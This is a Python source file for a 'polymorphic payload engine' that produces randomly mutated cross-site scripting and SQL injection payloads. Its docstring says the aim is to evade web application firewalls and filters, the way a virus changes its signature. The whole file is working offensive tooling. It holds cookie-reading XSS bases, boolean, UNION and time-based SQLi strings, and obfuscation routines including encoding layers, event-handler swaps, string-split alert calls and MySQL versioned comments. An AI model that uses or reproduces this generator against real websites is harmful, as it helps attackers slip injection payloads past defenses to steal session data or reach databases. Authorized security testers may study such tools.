import re
import random
import base64
import html
import string
from typing import Dict, List, Any


class PolymorphicEngine:
    """Polymorphic Payload Engine — generates payloads that mutate every time.
    
    Like a virus that changes its signature to evade antivirus,
    these payloads change their form to evade WAFs and filters.
    
    Each generation produces a UNIQUE payload that achieves the same goal
    but looks completely different to pattern-matching defenses.
    """

    def __init__(self):
        self.generation = 0

    def generate_xss_polymorphic(self, num: int = 20) -> List[Dict]:
        """Generate polymorphic XSS payloads."""
        base_payloads = [
            'alert(document.domain)',
            'alert(document.cookie)',
            'alert(1)',
            'prompt(document.cookie)',
            'confirm(document.domain)',
        ]
        
        results = []
        for _ in range(num):
            base = random.choice(base_payloads)
            mutated = self._mutate_xss(base)
            results.append({
                'payload': mutated,
                'type': 'polymorphic_xss',
                'generation': self.generation,
                'mutations': self._count_mutations(base, mutated),
            })
        
        self.generation += 1
        return results

    def _mutate_xss(self, payload: str) -> str:
        """Apply random mutations to XSS payload."""
        mutations = [
            self._insert_comments,
            self._case_variation,
            self._encoding_layers,
            self._whitespace_injection,
            self._tag_substitution,
            self._attribute_manipulation,
            self._event_handler_variation,
            self._javascript_obfuscation,
            self._unicode_substitution,
            self._null_byte_injection,
        ]
        
        # Apply 2-4 random mutations
        result = payload
        num_mutations = random.randint(2, 4)
        for _ in range(num_mutations):
            mutation = random.choice(mutations)
            result = mutation(result)
        
        return result

    def _insert_comments(self, payload: str) -> str:
        """Insert HTML/JS comments to break patterns."""
        comment_variants = ['<!-- -->', '/**/', '/* */', '<!---->', '/*-*/']
        comment = random.choice(comment_variants)
        
        # Insert at random position
        if len(payload) > 5:
            pos = random.randint(1, len(payload) - 1)
            return payload[:pos] + comment + payload[pos:]
        return comment + payload

    def _case_variation(self, payload: str) -> str:
        """Random case variation."""
        return ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)

    def _encoding_layers(self, payload: str) -> str:
        """Apply encoding layers."""
        encodings = [
            lambda p: html.escape(p),
            lambda p: ''.join(f'&#{ord(c)};' for c in p),
            lambda p: ''.join(f'\\x{ord(c):02x}' for c in p[:20]),
            lambda p: ''.join(f'\\u{ord(c):04x}' for c in p[:20]),
        ]
        encoding = random.choice(encodings)
        return encoding(payload)

    def _whitespace_injection(self, payload: str) -> str:
        """Inject unusual whitespace characters."""
        whitespace = ['\t', '\n', '\r', '\x0b', '\x0c', '\xa0']
        ws = random.choice(whitespace)
        
        # Insert around tag boundaries
        return payload.replace('<', f'<{ws}').replace('>', f'{ws}>')

    def _tag_substitution(self, payload: str) -> str:
        """Substitute HTML tags with equivalents."""
        substitutions = [
            ('<script', '<img src=x onerror='),
            ('alert', 'prompt'),
            ('alert', 'confirm'),
            ('alert', 'print'),
        ]
        result = payload
        for old, new in substitutions:
            if old in result and random.random() > 0.5:
                result = result.replace(old, new, 1)
        return result

    def _attribute_manipulation(self, payload: str) -> str:
        """Manipulate HTML attributes."""
        if 'onerror' in payload:
            alternatives = ['onload', 'onfocus', 'onmouseover', 'onclick', 'onblur']
            alt = random.choice(alternatives)
            return payload.replace('onerror', alt)
        return payload

    def _event_handler_variation(self, payload: str) -> str:
        """Use different event handlers."""
        handlers = [
            'onerror=alert(1)',
            'onload=alert(1)',
            'onfocus=alert(1)',
            'onmouseover=alert(1)',
            'onclick=alert(1)',
            'ontoggle=alert(1)',
            'onanimationstart=alert(1)',
            'ontransitionend=alert(1)',
        ]
        handler = random.choice(handlers)
        return f'<details open {handler}><summary>test</summary></details>'

    def _javascript_obfuscation(self, payload: str) -> str:
        """Obfuscate JavaScript code."""
        if 'alert' in payload:
            obfuscations = [
                'window["al"+"ert"](1)',
                'self["ale"+"rt"](1)',
                'top["al"+"ert"](1)',
                'parent["al"+"ert"](1)',
                'this["al"+"ert"](1)',
                'frames["al"+"ert"](1)',
                'globalThis["al"+"ert"](1)',
                'Reflect.apply(self["al"+"ert"],self,[1])',
                'new Function("ale"+"rt(1)")()',
            ]
            return random.choice(obfuscations)
        return payload

    def _unicode_substitution(self, payload: str) -> str:
        """Substitute characters with Unicode equivalents."""
        substitutions = {
            'a': ['\\u0061', '\\x61', 'a'],
            'l': ['\\u006c', '\\x6c', 'l'],
            'e': ['\\u0065', '\\x65', 'e'],
            'r': ['\\u0072', '\\x72', 'r'],
            't': ['\\u0074', '\\x74', 't'],
        }
        result = payload
        for char, alternatives in substitutions.items():
            if char in result and random.random() > 0.7:
                result = result.replace(char, random.choice(alternatives), 1)
        return result

    def _null_byte_injection(self, payload: str) -> str:
        """Inject null bytes."""
        if len(payload) > 5:
            pos = random.randint(1, len(payload) - 1)
            return payload[:pos] + '%00' + payload[pos:]
        return payload

    def _count_mutations(self, original: str, mutated: str) -> int:
        """Count how many characters differ."""
        if len(original) != len(mutated):
            return abs(len(original) - len(mutated))
        return sum(1 for a, b in zip(original, mutated) if a != b)

    def generate_sqli_polymorphic(self, num: int = 20) -> List[Dict]:
        """Generate polymorphic SQLi payloads."""
        base_payloads = [
            "' OR '1'='1",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "1' ORDER BY 1--",
        ]
        
        results = []
        for _ in range(num):
            base = random.choice(base_payloads)
            mutated = self._mutate_sqli(base)
            results.append({
                'payload': mutated,
                'type': 'polymorphic_sqli',
                'generation': self.generation,
            })
        
        return results

    def _mutate_sqli(self, payload: str) -> str:
        """Apply random mutations to SQLi payload."""
        mutations = [
            lambda p: p.replace(' ', '/**/'),
            lambda p: p.replace(' ', '%20'),
            lambda p: p.replace("'", "\\'"),
            lambda p: p.replace('OR', '/*!50000OR*/'),
            lambda p: p.replace('UNION', '/*!50000UNION*/'),
            lambda p: p.replace('SELECT', '/*!50000SELECT*/'),
            lambda p: p + '/*' + ''.join(random.choices(string.ascii_lowercase, k=5)) + '*/',
            lambda p: p.replace('--', '#'),
        ]
        
        result = payload
        num_mutations = random.randint(1, 3)
        for _ in range(num_mutations):
            mutation = random.choice(mutations)
            result = mutation(result)
        
        return result

    def get_stats(self) -> Dict:
        return {
            'generation': self.generation,
            'xss_mutations': 10,
            'sqli_mutations': 8,
        }